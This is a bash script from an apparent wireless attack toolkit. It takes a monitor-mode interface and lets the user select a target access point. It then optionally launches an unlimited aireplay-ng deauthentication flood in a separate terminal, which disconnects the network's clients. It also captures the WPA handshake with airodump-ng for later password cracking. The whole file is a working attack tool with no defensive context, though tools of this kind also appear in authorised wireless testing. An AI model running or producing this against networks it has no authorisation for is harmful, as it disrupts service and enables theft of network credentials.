#!/bin/bash

MON_IFACE=$(bash utils/get_monitor_iface.sh)

if [[ -z "$MON_IFACE" ]]; then
  echo "[-] Monitor mode not enabled"
  exit 1
fi

echo "[*] Capturing handshake"

TMP_FILE=$(mktemp)

python3 utils/select_target.py "$TMP_FILE"

TARGET=$(cat "$TMP_FILE")
rm "$TMP_FILE"

if [[ -z "$TARGET" || "$TARGET" != *","* ]]; then
  echo "[-] No valid target selected."
  exit 1
fi

BSSID=$(cut -d',' -f1 <<< "$TARGET")
CHANNEL=$(cut -d',' -f2 <<< "$TARGET")

echo
echo "================================="
echo " Target Selected"
echo " BSSID   : $BSSID"
echo " Channel : $CHANNEL"
echo "================================="
echo
echo "[w] Wait for handshake only"
echo "[d] Launch deauth attack in new terminal"
echo "[q] Cancel"
echo

read -p "Choice: " opt

case $opt in
  d|D)
    echo "[*] Launching deauth window..."

    # opens new terminal for deauth
    x-terminal-emulator -e bash -c \
    "echo 'Deauth running... Press Ctrl+C to stop'; aireplay-ng --deauth 0 -a $BSSID $MON_IFACE; exec bash" &
    ;;
  q|Q)
    exit 0
    ;;
  *)
    ;;
esac

echo
echo "[*] Starting capture... (Press CTRL+C to stop)"
echo

airodump-ng \
  --bssid "$BSSID" \
  --channel "$CHANNEL" \
  --write output/handshakes/handshake \
  "$MON_IFACE"

